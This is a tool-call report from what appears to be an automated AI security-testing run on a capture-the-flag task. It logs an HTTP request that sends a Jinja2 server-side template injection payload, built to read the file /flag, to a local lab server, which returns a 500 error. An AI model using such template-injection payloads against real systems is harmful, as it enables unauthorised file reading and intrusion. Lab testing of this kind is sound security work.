# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: ssti_rce_request_class
- **Call ID**: 3EL7OdePKrG17G2MRdy1mZkvKPL

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4'
https: auto
keyword: flag
method: GET
query-params: error_type={{request.__class__._load_form_data.__globals__.__builtins__.open('/flag').read()}}&error_message=test
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32788/error
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32788/error)
[info] request packet (382 bytes):
GET /error?error_type=%7B%7Brequest.__class__._load_form_data.__globals__.__builtins__.open%28%27%2Fflag%27%29.read%28%29%7D%7D&error_message=test HTTP/1.1
Host: 127.0.0.1:32788
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4


[info] remote 127.0.0.1:32788 is open
[info] dns: 143ns, connect: 173.83µs, server: 4.716987ms, total: 5.592999ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:382] saved to /home/djx/yakit-projects/temp/http-request-1704394392.txt
[info] response packet [size:516] saved to /home/djx/yakit-projects/temp/http-response-3689901757.txt
[info] response packet (516 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Thu, 28 May 2026 05:26:05 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

[info] searching keyword pattern: flag
``````````

## STDERR

(empty)
